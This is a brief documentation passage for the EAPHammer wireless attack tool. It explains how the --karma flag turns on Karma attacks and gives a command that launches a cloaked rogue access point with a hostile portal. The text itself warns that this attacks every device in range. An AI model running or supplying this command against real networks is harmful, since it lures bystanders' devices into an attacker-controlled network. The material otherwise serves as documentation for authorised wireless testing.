EAPHammer supports Karma attacks. Just add the --karma flag to whatever attack you're performing.

_**Warning: EAPHammer does not yet support the use of ACLs to limit the scope of Karma attacks. Using the --karma flag will cause EAPHammer to attack everything within range of your wireless card. The author of this software takes no responsibility for any legal issues, ruined careers, lost friendships, or hurt feelings that result from using the --karma flag.**_

With that out of the way, here's a usage example:
```
./eaphammer -i wlan0 
	--essid lulz \
	--cloaking full \
	-c 1 \
	--auth open \
	--hostile-portal \
	--karma
```
